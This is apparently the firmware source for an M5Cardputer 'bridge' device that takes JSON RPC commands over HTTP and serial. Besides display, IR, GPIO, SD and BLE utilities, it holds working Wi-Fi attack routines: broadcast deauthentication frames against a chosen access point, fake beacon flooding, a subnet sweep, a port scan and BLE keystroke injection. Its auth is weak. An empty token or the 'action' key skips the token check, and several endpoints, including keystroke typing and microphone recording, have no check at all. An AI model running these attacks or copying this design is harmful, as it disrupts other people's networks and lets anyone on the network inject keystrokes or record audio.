#include "common.h"
#include <HTTPClient.h>

Preferences prefs;
WebServer server(80);
int (*bNextJob)(const String&, const String&) = nullptr;

struct Job {
    int id = 0;
    bool active = false, done = false;
    String method, params, result;
    unsigned long t0 = 0;
    int sec = 0, counter = 0;
    uint8_t channel = 1;
} job;
static int jobSeq = 0;

volatile uint32_t cBeacon = 0, cProbe = 0, cData = 0, cMgmt = 0, cCtrl = 0, cTotal = 0;

void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
    cTotal++;
    if (type == WIFI_PKT_MGMT) {
        wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
        uint8_t sub = (p->payload[0] >> 4) & 0x0F;
        if (sub == 0x08) cBeacon++; else if (sub == 0x04) cProbe++; else cMgmt++;
    } else if (type == WIFI_PKT_DATA) cData++; else cCtrl++;
}

void restoreWifi() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    if (savedSSID.length()) { WiFi.mode(WIFI_STA); WiFi.begin(savedSSID.c_str(), savedPass.c_str()); }
}

bool jobBusy() { return job.active; }

void jobFinish(const String& res) {
    job.result = res; job.done = true; job.active = false;
    Serial.println("{\"event\":\"job_done\",\"id\":" + String(job.id) + "}");
}

static void sendDeauthFrame(const uint8_t* ap, const uint8_t* sta, uint8_t reason) {
    uint8_t p[26] = {0xC0,0x00,0x00,0x00};
    memcpy(p + 4, sta, 6); memcpy(p + 10, ap, 6); memcpy(p + 16, ap, 6);
    p[24] = reason;
    esp_wifi_80211_tx(WIFI_IF_STA, p, 26, false);
}

static void jobStart(int id, const String& method, const String& params) {
    job.id = id; job.method = method; job.params = params;
    job.t0 = millis(); job.counter = 0; job.channel = 1;
    job.active = true; job.done = false; job.result = "";

    JsonDocument d;
    if (params.length()) deserializeJson(d, params);
    job.sec = d["sec"] | 20;

    if (hwJobStart(method, params)) return;

    if (method == "deauth") {
        WiFi.disconnect();
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_channel(d["ch"] | 1, WIFI_SECOND_CHAN_NONE);
    } else if (method == "beacon") {
        WiFi.disconnect(); WiFi.mode(WIFI_STA); esp_wifi_set_promiscuous(true);
    } else if (method == "pktmon") {
        cBeacon = cProbe = cData = cMgmt = cCtrl = cTotal = 0;
        WiFi.disconnect(); WiFi.mode(WIFI_STA);
        esp_wifi_set_promiscuous_rx_cb(&snifferCb);
        esp_wifi_set_promiscuous(true);
        wifi_promiscuous_filter_t f = { .filter_mask = WIFI_PROMIS_FILTER_MASK_ALL };
        esp_wifi_set_promiscuous_filter(&f);
    }
}

static void jobTick() {
    if (!job.active) return;
    if (hwIsJob(job.method)) {
        if (hwJobTick()) jobFinish(hwJobResult());
        return;
    }

    unsigned long now = millis();
    bool over = (now - job.t0) >= (unsigned long)(job.sec * 1000);

    if (job.method == "deauth") {
        JsonDocument d; deserializeJson(d, job.params);
        uint8_t ap[6]; int v[6];
        sscanf(d["bssid"] | "FF:FF:FF:FF:FF:FF", "%x:%x:%x:%x:%x:%x", &v[0],&v[1],&v[2],&v[3],&v[4],&v[5]);
        for (int i = 0; i < 6; i++) ap[i] = v[i];
        uint8_t b[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        sendDeauthFrame(ap, b, 2);
        job.counter++;
        delay(25);
    } else if (job.method == "beacon") {
        static std::vector<String> names;
        if (names.empty()) {
            if (sdMounted && SD.exists("/ssids.txt")) {
                File f = SD.open("/ssids.txt");
                while (f && f.available()) {
                    String l = f.readStringUntil('\n'); l.trim();
                    if (l.length() && l.length() < 32) names.push_back(l);
                }
                if (f) f.close();
            }
            if (names.empty())
                names = {"FreeWiFi","Starbucks","Aeropuerto","Hotel_Guest","M5Stack","Cafe","MoviNet","FBI_Van"};
        }
        esp_wifi_set_channel(job.channel, WIFI_SECOND_CHAN_NONE);
        for (auto& s : names) {
            uint8_t fr[128];
            uint8_t mac[6] = {0x02,(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256)};
            fr[0] = 0x80; fr[1] = 0; fr[2] = 0; fr[3] = 0;
            memset(fr + 4, 0xFF, 6);
            memcpy(fr + 10, mac, 6); memcpy(fr + 16, mac, 6);
            memset(fr + 24, 0, 12);
            fr[32] = 0x64; fr[34] = 0x31; fr[35] = 0x04;
            int i = 36;
            uint8_t l = s.length();
            fr[i++] = 0x00; fr[i++] = l;
            memcpy(fr + i, s.c_str(), l); i += l;
            uint8_t rates[] = {0x01,0x08,0x82,0x84,0x8b,0x96,0x0c,0x12,0x18,0x24};
            memcpy(fr + i, rates, sizeof(rates)); i += sizeof(rates);
            fr[i++] = 0x03; fr[i++] = 0x01; fr[i++] = job.channel;
            esp_wifi_80211_tx(WIFI_IF_STA, fr, i, false);
            job.counter++;
            delay(3);
        }
        job.channel = (job.channel % 11) + 1;
    } else if (job.method == "pktmon") {
        static unsigned long lastHop = 0;
        if (now - lastHop > 250) { lastHop = now; job.channel = (job.channel % 13) + 1; esp_wifi_set_channel(job.channel, WIFI_SECOND_CHAN_NONE); }
        delay(10);
    } else if (job.method == "sweep") {
        JsonDocument d; deserializeJson(d, job.params);
        String prefix = d["prefix"] | "192.168.1";
        String ip = prefix + "." + String(job.counter + 1);
        WiFiClient c;
        if (c.connect(ip.c_str(), 80, 120) || c.connect(ip.c_str(), 443, 120)) job.result += ip + "\n";
        c.stop();
        job.counter++;
        if (job.counter >= 254) over = true;
        delay(15);
    } else if (job.method == "portscan") {
        static const uint16_t ports[] = {21,22,23,25,53,80,110,139,143,443,445,554,1883,3306,3389,5000,8000,8080,8443,9100};
        JsonDocument d; deserializeJson(d, job.params);
        String ip = d["ip"] | "";
        if (job.counter < (int)(sizeof(ports) / sizeof(ports[0]))) {
            WiFiClient c;
            if (c.connect(ip.c_str(), ports[job.counter], 250)) job.result += String(ports[job.counter]) + "\n";
            c.stop();
            job.counter++;
        } else over = true;
        delay(10);
    }

    if (keyExit() || over) {
        if (job.method == "beacon") esp_wifi_set_promiscuous(false);
        if (job.method == "pktmon") { esp_wifi_set_promiscuous(false); esp_wifi_set_promiscuous_rx_cb(NULL); }
        if (job.method == "deauth" || job.method == "beacon" || job.method == "pktmon") restoreWifi();

        if (job.method == "pktmon")
            jobFinish("{\"total\":" + String((uint32_t)cTotal) + ",\"beacon\":" + String((uint32_t)cBeacon) +
                      ",\"probe\":" + String((uint32_t)cProbe) + ",\"data\":" + String((uint32_t)cData) + "}");
        else if (job.method == "portscan" || job.method == "sweep")
            jobFinish("{\"count\":" + String(job.counter) + ",\"items\":\"" + job.result + "\"}");
        else
            jobFinish("{\"count\":" + String(job.counter) + "}");
    }
}

String rpcError(int code, const String& msg) {
    return "{\"ok\":false,\"code\":" + String(code) + ",\"error\":\"" + msg + "\"}";
}

bool authOk(const String& tok) { return rpcToken.length() == 0 || tok == rpcToken; }

String rpcCall(const String& method, const String& params) {
    String h;
    if (hwCall(method, params, h)) return h;

    JsonDocument p;
    if (params.length()) deserializeJson(p, params);

    if (method == "deauth" || method == "beacon" || method == "pktmon" ||
        method == "sweep" || method == "portscan") {
        if (job.active) return rpcError(409, "job ocupado");
        jobSeq++;
        jobStart(jobSeq, method, params);
        return "{\"ok\":true,\"job\":" + String(jobSeq) + "}";
    }
    if (method == "job") {
        int id = p["id"] | 0;
        if (!job.done || id != job.id) return "{\"ok\":true,\"state\":\"running\"}";
        return "{\"ok\":true,\"state\":\"done\",\"result\":" + job.result + "}";
    }
    if (method == "cancel") { if (job.active) job.sec = 0; return "{\"ok\":true}"; }

    if (method == "hardware") {
        JsonDocument o;
        o["battery"] = M5Cardputer.Power.getBatteryLevel();
        o["charging"] = M5Cardputer.Power.isCharging();
        o["free_heap"] = ESP.getFreeHeap();
        o["ip"] = WiFi.localIP().toString();
        o["rssi"] = WiFi.RSSI();
        o["sd"] = sdMounted;
        o["ble"] = bleKeyboard.isConnected();
        o["version"] = "bridge-3.1-unified";
        String s; serializeJson(o, s);
        return "{\"ok\":true,\"data\":" + s + "}";
    }
    if (method == "display") { setOut(String(p["text"] | "")); return "{\"ok\":true}"; }
    if (method == "beep") { M5Cardputer.Speaker.tone(p["freq"] | 1200, p["ms"] | 150); return "{\"ok\":true}"; }
    if (method == "ir" || method == "ir_send") {
        String proto = String(p["proto"] | "NEC"); proto.toUpperCase();
        uint64_t a = strtoull(String(p["addr"] | "0").c_str(), NULL, 0);
        uint64_t c = strtoull(String(p["cmd"] | "0").c_str(), NULL, 0);
        if (proto == "NEC") irsend.sendNEC(irsend.encodeNEC(a, c));
        else if (proto == "SAMSUNG") irsend.sendSAMSUNG(c);
        else if (proto == "SONY") irsend.sendSony(c, 12);
        else if (proto == "LG") irsend.sendLG(c);
        else return rpcError(400, "proto");
        return "{\"ok\":true}";
    }
    if (method == "gpio_write") {
        int pin = p["pin"] | -1;
        if (pin <= 0 || pin == 12 || pin == 14 || pin == 39 || pin == 40 || pin == 44) return rpcError(403, "pin");
        pinMode(pin, OUTPUT);
        digitalWrite(pin, (p["val"] | 0) ? HIGH : LOW);
        return "{\"ok\":true}";
    }
    if (method == "gpio_read") {
        int pin = p["pin"] | -1;
        if (pin <= 0) return rpcError(400, "pin");
        pinMode(pin, INPUT);
        JsonDocument o; o["digital"] = digitalRead(pin); o["analog"] = analogRead(pin);
        String s; serializeJson(o, s);
        return "{\"ok\":true,\"data\":" + s + "}";
    }
    if (method == "wifi_scan") {
        int n = WiFi.scanNetworks();
        JsonDocument o; JsonArray a = o["networks"].to<JsonArray>();
        for (int i = 0; i < n; i++) {
            JsonObject x = a.add<JsonObject>();
            x["ssid"] = WiFi.SSID(i); x["bssid"] = WiFi.BSSIDstr(i); x["rssi"] = WiFi.RSSI(i); x["ch"] = WiFi.channel(i);
        }
        WiFi.scanDelete();
        String s; serializeJson(o, s);
        return "{\"ok\":true,\"data\":" + s + "}";
    }
    if (method == "wifi_connect") {
        savedSSID = String(p["ssid"] | ""); savedPass = String(p["pass"] | "");
        prefs.putString("ssid", savedSSID); prefs.putString("pass", savedPass);
        WiFi.mode(WIFI_STA); WiFi.begin(savedSSID.c_str(), savedPass.c_str());
        unsigned long t = millis();
        while (WiFi.status() != WL_CONNECTED && millis() - t < 12000) delay(300);
        wifiConnected = WiFi.status() == WL_CONNECTED;
        return wifiConnected ? "{\"ok\":true,\"ip\":\"" + WiFi.localIP().toString() + "\"}" : rpcError(408, "timeout");
    }
    if (method == "wifi_status") {
        JsonDocument o;
        o["connected"] = wifiConnected; o["ip"] = WiFi.localIP().toString(); o["rssi"] = WiFi.RSSI();
        String s; serializeJson(o, s);
        return "{\"ok\":true,\"data\":" + s + "}";
    }
    if (method == "ble_scan") {
        BLEScan* s = BLEDevice::getScan();
        s->setActiveScan(true);
        BLEScanResults r = s->start(p["sec"] | 5, false);
        JsonDocument o; JsonArray a = o["devices"].to<JsonArray>();
        for (int i = 0; i < r.getCount(); i++) {
            BLEAdvertisedDevice d = r.getDevice(i);
            JsonObject x = a.add<JsonObject>();
            x["addr"] = d.getAddress().toString().c_str();
            if (d.haveName()) x["name"] = d.getName().c_str();
            x["rssi"] = d.getRSSI();
        }
        s->clearResults();
        String out; serializeJson(o, out);
        return "{\"ok\":true,\"data\":" + out + "}";
    }
    if (method == "hid_type") {
        enableBleHid();
        if (!bleKeyboard.isConnected()) return rpcError(503, "ble");
        bleKeyboard.print(String(p["text"] | ""));
        if (p["enter"] | false) bleKeyboard.write(KEY_RETURN);
        return "{\"ok\":true}";
    }
    if (method == "sd_list") {
        if (!sdMounted) return rpcError(503, "sin sd");
        File d = SD.open(String(p["dir"] | "/"));
        JsonDocument o; JsonArray a = o["files"].to<JsonArray>();
        if (d && d.isDirectory()) {
            File e = d.openNextFile();
            while (e) {
                JsonObject x = a.add<JsonObject>();
                x["name"] = String(e.name()); x["size"] = e.size(); x["dir"] = e.isDirectory();
                e = d.openNextFile();
            }
        }
        String s; serializeJson(o, s);
        return "{\"ok\":true,\"data\":" + s + "}";
    }
    if (method == "sd_read") {
        if (!sdMounted || !SD.exists(String(p["path"] | ""))) return rpcError(404, "no existe");
        File f = SD.open(String(p["path"] | ""));
        String s = "";
        while (f.available() && s.length() < 4096) s += (char)f.read();
        f.close();
        JsonDocument o; o["text"] = s;
        String out; serializeJson(o, out);
        return "{\"ok\":true,\"data\":" + out + "}";
    }
    if (method == "sd_write") {
        if (!sdMounted) return rpcError(503, "sin sd");
        File f = SD.open(String(p["path"] | ""), (p["append"] | false) ? FILE_APPEND : FILE_WRITE);
        if (!f) return rpcError(500, "sd");
        f.print(String(p["data"] | "")); f.close();
        return "{\"ok\":true}";
    }
    if (method == "sd_delete") {
        if (!sdMounted) return rpcError(503, "sin sd");
        return SD.remove(String(p["path"] | "")) ? "{\"ok\":true}" : rpcError(500, "delete");
    }
    if (method == "mic_record") {
        if (!recordMicToSD("/rec.wav", p["sec"] | 4)) return rpcError(500, "grabacion");
        return "{\"ok\":true,\"path\":\"/rec.wav\"}";
    }
    if (method == "voice_ask") {
        captureAndSendVoice(p["sec"] | 4);
        return "{\"ok\":true}";
    }
    if (method == "play_mp3") {
        return playMp3FromSD(String(p["path"] | "/tts.mp3").c_str()) ? "{\"ok\":true}" : rpcError(404, "mp3");
    }
    if (method == "play_url") {
        return downloadAndPlayMp3(String(p["url"] | "")) ? "{\"ok\":true}" : rpcError(502, "play_url");
    }
    if (method == "command") {
        sendCommandToAssistant(String(p["cmd"] | ""));
        return "{\"ok\":true}";
    }
    if (method == "token") {
        rpcToken = String(p["token"] | "");
        prefs.putString("token", rpcToken);
        return "{\"ok\":true}";
    }
    if (method == "reboot") { delay(200); ESP.restart(); return "{\"ok\":true}"; }

    return rpcError(404, "metodo");
}

void handleRpcBody(const String& body, String& out) {
    JsonDocument d;
    if (deserializeJson(d, body)) { out = rpcError(400, "json"); return; }
    String method = String(d["method"] | d["action"] | "");
    if (!method.length()) { out = rpcError(400, "method"); return; }
    if (d["method"].is<const char*>() && !authOk(String(d["token"] | ""))) { out = rpcError(401, "token"); return; }
    String params;
    if (d["params"].is<JsonObject>()) serializeJson(d["params"], params);
    else serializeJson(d, params);
    out = rpcCall(method, params);
}

void setupEndpoints() {
    server.on("/rpc", HTTP_POST, []() {
        String out;
        handleRpcBody(server.arg("plain"), out);
        server.send(200, "application/json", out);
    });
    server.on("/job", HTTP_GET, []() {
        if (!authOk(server.arg("token"))) { server.send(401, "application/json", rpcError(401, "token")); return; }
        JsonDocument p; p["id"] = server.arg("id").toInt();
        String pl; serializeJson(p, pl);
        server.send(200, "application/json", rpcCall("job", pl));
    });
    server.on("/display", HTTP_POST, []() {
        if (server.hasArg("text")) { setOut(server.arg("text")); server.send(200, "text/plain", "OK"); }
        else server.send(400, "text/plain", "Falta text");
    });
    server.on("/beep", HTTP_POST, []() {
        M5Cardputer.Speaker.tone(server.hasArg("freq") ? server.arg("freq").toInt() : 1200,
                                  server.hasArg("ms") ? server.arg("ms").toInt() : 150);
        server.send(200, "text/plain", "OK");
    });
    server.on("/speaker/play_mp3", HTTP_POST, []() {
        if (server.hasArg("url")) {
            bool ok = downloadAndPlayMp3(server.arg("url"));
            server.send(ok ? 200 : 500, "text/plain", ok ? "MP3 reproducido" : "Error MP3");
        } else if (server.hasArg("path")) {
            bool ok = playMp3FromSD(server.arg("path").c_str());
            server.send(ok ? 200 : 404, "text/plain", ok ? "MP3 reproducido" : "No encontrado");
        } else server.send(400, "text/plain", "Falta url o path");
    });
    server.on("/mic/record", HTTP_GET, []() {
        if (!sdMounted) { server.send(503, "text/plain", "Sin SD"); return; }
        int sec = server.hasArg("sec") ? server.arg("sec").toInt() : 4;
        if (recordMicToSD("/api_rec.wav", sec)) {
            File f = SD.open("/api_rec.wav", FILE_READ);
            server.streamFile(f, "audio/wav");
            f.close();
        } else server.send(500, "text/plain", "Error grabando");
    });
    server.on("/hardware", HTTP_GET, []() { server.send(200, "application/json", rpcCall("hardware", "")); });
    server.on("/wifi_scan", HTTP_GET, []() { server.send(200, "application/json", rpcCall("wifi_scan", "")); });
    server.on("/ble_scan", HTTP_GET, []() {
        int sec = server.hasArg("sec") ? min((int)server.arg("sec").toInt(), 10) : 4;
        server.send(200, "application/json", rpcCall("ble_scan", "{\"sec\":" + String(sec) + "}"));
    });
    server.on("/ir_send", HTTP_POST, []() {
        JsonDocument d;
        d["proto"] = server.hasArg("proto") ? server.arg("proto") : "NEC";
        d["addr"] = server.hasArg("addr") ? server.arg("addr") : "0";
        d["cmd"] = server.hasArg("cmd") ? server.arg("cmd") : "0";
        String pl; serializeJson(d, pl);
        server.send(200, "application/json", rpcCall("ir", pl));
    });
    server.on("/hid_type", HTTP_POST, []() {
        JsonDocument d;
        d["text"] = server.arg("text");
        d["enter"] = (server.hasArg("enter") && server.arg("enter") == "1");
        String pl; serializeJson(d, pl);
        server.send(200, "application/json", rpcCall("hid_type", pl));
    });
    server.on("/", HTTP_GET, []() { server.send(200, "text/plain", "Cardputer Bridge v3.1 Unified"); });
    server.begin();
}

void handleSerial() {
    if (!Serial.available()) return;
    String line = Serial.readStringUntil('\n');
    line.trim();
    if (!line.length()) return;
    String out;
    handleRpcBody(line, out);
    Serial.println(out);
}

void bridgeTick() { jobTick(); }

int bridgeEnqueue(const String& method, const String& params) {
    jobSeq++;
    jobStart(jobSeq, method, params);
    return jobSeq;
}
